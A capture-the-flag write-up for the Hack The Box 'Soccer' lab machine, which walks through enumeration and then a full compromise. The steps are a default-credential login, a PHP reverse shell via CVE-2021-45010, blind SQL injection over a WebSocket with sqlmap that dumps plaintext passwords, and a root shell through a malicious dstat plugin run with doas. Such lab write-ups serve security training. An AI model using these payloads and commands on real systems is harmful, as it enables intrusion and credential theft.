# Soccer

[Machine link](https://app.hackthebox.com/machines/Soccer)

![Machine Badge](https://img.shields.io/badge/Machine-Soccer-green)
![OS](https://img.shields.io/badge/OS-Linux-orange)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-yellow)

| Property         | Value                                                                                                                               |
| ---------------- | ----------------------------------------------------------------------------------------------------------------------------------- |
| **OS**           | Linux                                                                                                                               |
| **Difficulty**   | Easy                                                                                                                                |
| **Release Date** | 2022-12-17                                                                                                                          |
| **Retire Date**  | 2023-06-10                                                                                                                          |
| **IP**           | `10.129.3.233`                                                                                                                      |
| **Techniques**   | Directory fuzzing (`ffuf`), Default credentials, Tiny File Manager RCE (`CVE-2021-45010`), WebSocket blind SQLi (`sqlmap`), `doas` + `dstat` custom Python plugin privesc |
| **Tags**         | `#web` `#sqli` `#websocket` `#privesc` `#linux`                                                                                     |

---

## Summary

**Soccer** is an easy Linux machine featuring a foothold via default credentials on an unlinked instance of **Tiny File Manager** (`2.4.3`), which is vulnerable to authenticated remote code execution (`CVE-2021-45010`). Enumerating the nginx configuration reveals an internal virtual host (`soc-player.soccer.htb`) backed by a WebSocket endpoint on port `9091` that is vulnerable to blind SQL injection. Dumping the `soccer_db` database with `sqlmap` leaks SSH credentials for `player`. Finally, `player` can run `/usr/bin/dstat` as root without a password via `doas`, allowing privilege escalation by dropping a custom Python plugin into the writable `/usr/local/share/dstat` directory.

---

## Enumeration

### Nmap Scan

```console
nmap -sC -A 10.129.3.233
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-21 11:12 +0100
Nmap scan report for 10.129.3.233
Host is up (0.18s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE         VERSION
22/tcp   open  ssh             OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 ad:0d:84:a3:fd:cc:98:a4:78:fe:f9:49:15:da:e1:6d (RSA)
|   256 df:d6:a3:9f:68:26:9d:fc:7c:6a:0c:29:e9:61:f0:0c (ECDSA)
|_  256 57:97:56:5d:ef:79:3c:2f:cb:db:35:ff:f1:7c:61:5c (ED25519)
80/tcp   open  http            nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://soccer.htb/
|_http-server-header: nginx/1.18.0 (Ubuntu)
9091/tcp open  xmltec-xmlmail?
| fingerprint-strings:
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, Help, RPCCheck, SSLSessionReq, drda, informix:
|     HTTP/1.1 400 Bad Request
|     Connection: close
|   GetRequest:
|     HTTP/1.1 404 Not Found
|     Content-Security-Policy: default-src 'none'
|     X-Content-Type-Options: nosniff
|     Content-Type: text/html; charset=utf-8
|     Content-Length: 139
|     Date: Mon, 21 Dec 2026 10:12:48 GMT
|     Connection: close
|     <!DOCTYPE html>
|     <html lang="en">
|     <head>
|     <meta charset="utf-8">
|     <title>Error</title>
|     </head>
|     <body>
|     <pre>Cannot GET /</pre>
|     </body>
|     </html>
|   HTTPOptions, RTSPRequest:
|     HTTP/1.1 404 Not Found
|     Content-Security-Policy: default-src 'none'
|     X-Content-Type-Options: nosniff
|     Content-Type: text/html; charset=utf-8
|     Content-Length: 143
|     Date: Mon, 21 Dec 2026 10:12:49 GMT
|     Connection: close
|     <!DOCTYPE html>
|     <html lang="en">
|     <head>
|     <meta charset="utf-8">
|     <title>Error</title>
|     </head>
|     <body>
|     <pre>Cannot OPTIONS /</pre>
|     </body>
|_    </html>
```

On entering the IP into our browser, it redirects to `soccer.htb`, so we add it to `/etc/hosts`:

```bash
echo "10.129.3.233 soccer.htb" | sudo tee -a /etc/hosts
```

### Task 1

**What version of nginx is running on Soccer?**

**ans:** `1.18.0`

### Task 2

**What directory is hosting a file manager but not linked to anywhere on the site?**

```console
ffuf -u http://soccer.htb/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : http://soccer.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

tiny                    [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 203ms]
```

**ans:** `/tiny`

### Task 3

**Find creds for the application and log in. What version of Tiny File Manager is running on Soccer?**

I looked up the default credentials for `Tiny File Manager` and found `admin` / `admin@123`.

**ans:** `2.4.3`

### Task 4

**What is the name of the directory on the file manager do you have write access to?**

After signing in, `tiny > uploads` has permissions `0757`, giving `others` read, write, and execute access.

**ans:** `uploads`

### Task 5

**There is another virtual host configured in nginx. What is the hostname?**

To find that, we need access to the server first. Looking up `Tiny File Manager`, we find an RCE vulnerability (`CVE-2021-45010`). We upload a PHP reverse shell (`https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php`) with our IP and port, then set up a listener:

```bash
nc -lvnp 4444
listening on [any] 4444 ...
```

Upload it, head back to the file manager, click on the file, and click `open`. We receive a connection on our listener:

```console
connect to [10.10.14.177] from (UNKNOWN) [10.129.3.233] 35394
Linux soccer 5.4.0-135-generic #152-Ubuntu SMP Wed Nov 23 20:19:22 UTC 2022 x86_64 x86_64 x86_64 GNU/Linux
 11:00:00 up 51 min,  0 users,  load average: 0.00, 0.01, 0.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$ ls
bin
boot
```

To get the vhost, head over to nginx config file and you'd find it in `sites-available`:

```console
$ cd /etc/nginx
$ ls
conf.d
fastcgi.conf
fastcgi_params
koi-utf
koi-win
mime.types
modules-available
modules-enabled
nginx.conf
proxy_params
scgi_params
sites-available
sites-enabled
snippets
uwsgi_params
win-utf
$ cat sites-available
cat: sites-available: Is a directory
$ cd sites-available
$ ls
default
soc-player.htb
$ cat soc-player.htb
server {
	listen 80;
	listen [::]:80;

	server_name soc-player.soccer.htb;

	root /root/app/views;

	location / {
		proxy_pass http://localhost:3000;
		proxy_http_version 1.1;
		proxy_set_header Upgrade $http_upgrade;
		proxy_set_header Connection 'upgrade';
		proxy_set_header Host $host;
		proxy_cache_bypass $http_upgrade;
	}

}
```

**ans:** `soc-player.soccer.htb`

### Task 6

**On loading the /check page on the new site, what is the full URL of the connection made to port 9091?**

Add the new site to `/etc/hosts`:

```bash
echo "10.129.3.233 soc-player.soccer.htb" | sudo tee -a /etc/hosts
```

Visit `http://soc-player.soccer.htb/check`—you are asked to log in first, so visit `http://soc-player.soccer.htb/login`, create an account, and return to `/check`. Viewing the page source reveals the WebSocket URL connecting to port `9091`.

**ans:** `ws://soc-player.soccer.htb:9091`

### Task 7

**What is the one non-default database found on the target?**

When we enter our ticket ID into the input box, we get the remaining days for the ticket. This endpoint is vulnerable to SQL injection.

Now we use `sqlmap`:

```console
sqlmap -u "ws://soc-player.soccer.htb:9091" --data '{"id": "*"}' --dbs --threads 10 --level 5 --risk 3 --batch
        ___
       __H__
 ___ ___[(]_____ ___ ___  {1.10.10#stable}
|_ -| . ["]     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 12:15:40 /2026-12-21/

custom injection marker ('*') found in POST body. Do you want to process it? [Y/n/q] Y
JSON data found in POST body. Do you want to process it? [Y/n/q] Y
[12:15:40] [INFO] testing connection to the target URL
[12:15:44] [INFO] testing if the target URL content is stable
[12:15:44] [INFO] target URL content is stable
[12:19:31] [INFO] the back-end DBMS is MySQL
back-end DBMS: MySQL >= 5.0.12
[12:19:34] [INFO] fetching database names
[12:19:34] [INFO] fetching number of databases
[12:19:34] [INFO] retrieved: 5
[12:19:37] [INFO] retrieving the length of query output
[12:19:37] [INFO] retrieved: 5
[12:19:45] [INFO] retrieved: mysql
[12:19:45] [INFO] retrieving the length of query output
[12:19:45] [INFO] retrieved: 18
[12:19:56] [INFO] retrieved: information_schema
[12:19:56] [INFO] retrieving the length of query output
[12:19:56] [INFO] retrieved: 18
[12:20:06] [INFO] retrieved: performance_schema
[12:20:06] [INFO] retrieving the length of query output
[12:20:06] [INFO] retrieved: 3
[12:20:11] [INFO] retrieved: sys
[12:20:11] [INFO] retrieving the length of query output
[12:20:11] [INFO] retrieved: 9
[12:20:18] [INFO] retrieved: soccer_db
available databases [5]:
[*] information_schema
[*] mysql
[*] performance_schema
[*] soccer_db
[*] sys

[12:20:18] [INFO] fetched data logged to text files under '/home/dreamer/.local/share/sqlmap/output/soc-player.soccer.htb'

[*] ending @ 12:20:18 /2026-12-21/
```

**ans:** `soccer_db`

### Task 8: User Flag

Now we dump the contents of the `soccer_db` database, where we find the username `player` and password:

```console
sqlmap -u "ws://soc-player.soccer.htb:9091" --data '{"id": "*"}' --threads 10 -D soccer_db --dump --batch
        ___
       __H__
 ___ ___[)]_____ ___ ___  {1.10.10#stable}
|_ -| . ["]     | .'| . |
|___|_  [']_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 12:23:18 /2026-12-21/

custom injection marker ('*') found in POST body. Do you want to process it? [Y/n/q] Y
JSON data found in POST body. Do you want to process it? [Y/n/q] Y
[12:23:18] [INFO] resuming back-end DBMS 'mysql'
[12:23:18] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: JSON #1* ((custom) POST)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause
    Payload: {"id": "-6446 OR 9681=9681"}

    Type: time-based blind
    Title: MySQL >= 5.0.12 time-based blind - Parameter replace
    Payload: {"id": "(CASE WHEN (6423=6423) THEN !SLEEP(5) ELSE 6423 END)"}
---
[12:23:22] [INFO] the back-end DBMS is MySQL
back-end DBMS: MySQL >= 5.0.12
[12:23:22] [INFO] fetching tables for database: 'soccer_db'
[12:23:22] [INFO] fetching number of tables for database 'soccer_db'
[12:23:23] [INFO] retrieved: 1
[12:23:34] [INFO] retrieved: accounts
[12:23:34] [INFO] fetching columns for table 'accounts' in database 'soccer_db'
[12:23:34] [INFO] retrieved: 4
[12:23:37] [INFO] starting 4 threads
[12:23:45] [INFO] retrieved: id
[12:23:46] [INFO] retrieved: email
[12:23:48] [INFO] retrieved: username
[12:23:50] [INFO] retrieved: password
[12:23:50] [INFO] retrieving the length of query output
[12:23:50] [INFO] retrieved: 1
[12:23:53] [INFO] retrieved: 0
[12:23:55] [INFO] retrieving the length of query output
[12:23:55] [INFO] retrieved: 1
[12:23:58] [INFO] retrieved: 0
[12:24:01] [INFO] retrieving the length of query output
[12:24:01] [INFO] retrieved: 1
[12:24:03] [INFO] retrieved: 0
[12:24:06] [INFO] retrieving the length of query output
[12:24:06] [INFO] retrieved: 1
[12:24:09] [INFO] retrieved: 0
[12:24:12] [INFO] fetching entries for table 'accounts' in database 'soccer_db'
[12:24:12] [INFO] fetching number of entries for table 'accounts' in database 'soccer_db'
[12:24:12] [INFO] retrieved: 2
[12:24:14] [INFO] starting 8 threads
[12:24:30] [INFO] retrieved: '1324'
[12:24:32] [INFO] retrieved: '88859'
[12:24:36] [INFO] retrieved: 'carlos'
[12:24:37] [INFO] retrieved: 'player'
[12:24:42] [INFO] retrieved: 'carlos123'
[12:24:59] [INFO] retrieved: 'player@player.htb'
[12:25:09] [INFO] retrieved: 'PlayerOftheMatch2022'
[12:25:10] [INFO] retrieved: 'rinaapaatel@gmail.com'
Database: soccer_db
Table: accounts
[2 entries]
+-------+-----------------------+----------------------+----------+
| id    | email                 | password             | username |
+-------+-----------------------+----------------------+----------+
| 1324  | player@player.htb     | PlayerOftheMatch2022 | player   |
| 88859 | rinaapaatel@gmail.com | carlos123            | carlos   |
+-------+-----------------------+----------------------+----------+

[12:25:10] [INFO] table 'soccer_db.accounts' dumped to CSV file '/home/dreamer/.local/share/sqlmap/output/soc-player.soccer.htb/dump/soccer_db/accounts.csv'
[12:25:10] [INFO] fetched data logged to text files under '/home/dreamer/.local/share/sqlmap/output/soc-player.soccer.htb'

[*] ending @ 12:25:10 /2026-12-21/
```

After we SSH into the victim server using the newly found credentials:

```bash
ssh player@10.129.3.233
player@soccer:~$ ls
user.txt
player@soccer:~$ cat user.txt
8c06…224b
```

### Task 9

**Which binary that is similar to sudo is found on the target machine and has the SetUID bit set?**

```console
player@soccer:~$ find / -perm -4000 -type f 2>/dev/null
/usr/local/bin/doas
/usr/lib/snapd/snap-confine
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
...
```

**ans:** `doas`

### Task 10

**What command can the player user run as root with doas without a password?**

We run `man /usr/local/bin/doas` to locate its configuration file, then run `cat /usr/local/etc/doas.conf`, which shows:

```console
permit nopass player as root cmd /usr/bin/dstat
```

**ans:** `/usr/bin/dstat`

### Task 11

**Which directory can be used to host plugins for dstat command when run as root and is writable by the player user?**

Viewing the manual page for `dstat` shows that custom plugins can be loaded from a directory in the local share path:

**ans:** `/usr/local/share/dstat`

### Task 12: Root Flag

With `doas` allowing `player` to run `/usr/bin/dstat` as root without a password, we can escalate privileges by creating a custom plugin in `/usr/local/share/dstat` and invoking it:

```console
player@soccer:/usr/share/doc/dstat$ cd /usr/share/dstat
player@soccer:/usr/share/dstat$ ls
__pycache__              dstat_mongodb_opcount.py      dstat_snooze.py
dstat.py                 dstat_mongodb_queue.py        dstat_squid.py
dstat_battery.py         dstat_mongodb_stats.py        dstat_test.py
dstat_battery_remain.py  dstat_mysql5_cmds.py          dstat_thermal.py
dstat_condor_queue.py    dstat_mysql5_conn.py          dstat_top_bio.py
dstat_cpufreq.py         dstat_mysql5_innodb.py        dstat_top_bio_adv.py
dstat_dbus.py            dstat_mysql5_innodb_basic.py  dstat_top_childwait.py
dstat_disk_avgqu.py      dstat_mysql5_innodb_extra.py  dstat_top_cpu.py
dstat_disk_avgrq.py      dstat_mysql5_io.py            dstat_top_cpu_adv.py
dstat_disk_svctm.py      dstat_mysql5_keys.py          dstat_top_cputime.py
dstat_disk_tps.py        dstat_mysql_io.py             dstat_top_cputime_avg.py
dstat_disk_util.py       dstat_mysql_keys.py           dstat_top_int.py
dstat_disk_wait.py       dstat_net_packets.py          dstat_top_io.py
dstat_dstat.py           dstat_nfs3.py                 dstat_top_io_adv.py
dstat_dstat_cpu.py       dstat_nfs3_ops.py             dstat_top_latency.py
dstat_dstat_ctxt.py      dstat_nfsd3.py                dstat_top_latency_avg.py
dstat_dstat_mem.py       dstat_nfsd3_ops.py            dstat_top_mem.py
dstat_fan.py             dstat_nfsd4_ops.py            dstat_top_oom.py
dstat_freespace.py       dstat_nfsstat4.py             dstat_utmp.py
dstat_fuse.py            dstat_ntp.py                  dstat_vm_cpu.py
dstat_gpfs.py            dstat_postfix.py              dstat_vm_mem.py
dstat_gpfs_ops.py        dstat_power.py                dstat_vm_mem_adv.py
dstat_helloworld.py      dstat_proc_count.py           dstat_vmk_hba.py
dstat_ib.py              dstat_qmail.py                dstat_vmk_int.py
dstat_innodb_buffer.py   dstat_redis.py                dstat_vmk_nic.py
dstat_innodb_io.py       dstat_rpc.py                  dstat_vz_cpu.py
dstat_innodb_ops.py      dstat_rpcd.py                 dstat_vz_io.py
dstat_jvm_full.py        dstat_sendmail.py             dstat_vz_ubc.py
dstat_jvm_vm.py          dstat_snmp_cpu.py             dstat_wifi.py
dstat_lustre.py          dstat_snmp_load.py            dstat_zfs_arc.py
dstat_md_status.py       dstat_snmp_mem.py             dstat_zfs_l2arc.py
dstat_memcache_hits.py   dstat_snmp_net.py             dstat_zfs_zil.py
dstat_mongodb_conn.py    dstat_snmp_net_err.py
dstat_mongodb_mem.py     dstat_snmp_sys.py
player@soccer:/usr/share/dstat$ python3 dstat.py
You did not select any stats, using -cdngy by default.
--total-cpu-usage-- -dsk/total- -net/total- ---paging-- ---system--
usr sys idl wai stl| read  writ| recv  send|  in   out | int   csw
  1   0  99   0   0|  99k   24k|   0     0 |   0     0 | 345   552
  0   0 100   0   0|   0     0 | 198B  790B|   0     0 | 236   472
  1   0  99   0   0|   0     0 |  66B  342B|   0     0 | 228   473
  0   1  99   0   0|   0    20k| 158B  342B|   0     0 | 232   466
  0   0 100   0   0|   0     0 | 677B  350B|   0     0 | 235   465
  1   0  99   0   0|   0     0 | 544B  342B|   0     0 | 239   488
  0   0 100   0   0|   0     0 |  66B  342B|   0     0 | 226   451
  0   0  99   0   0|   0     0 |  66B  342B|   0     0 | 241   484
  0   0 100   0   0|   0    12k|  66B  342B|   0     0 | 234   468 ^C
player@soccer:/usr/share/dstat$ vim dstat.py
player@soccer:/usr/share/dstat$ echo 'import os; os.system("/bin/bash")' > /usr/local/share/dstat/dstat_pwn.py
player@soccer:/usr/share/dstat$ doas /usr/bin/dstat --pwn
/usr/bin/dstat:2619: DeprecationWarning: the imp module is deprecated in favour of importlib; see the module's documentation for alternative uses
  import imp
root@soccer:/usr/share/dstat# cd /root
root@soccer:~# ls
app  root.txt  run.sql  snap
root@soccer:~# cat root.txt
3ceb…26c5
```
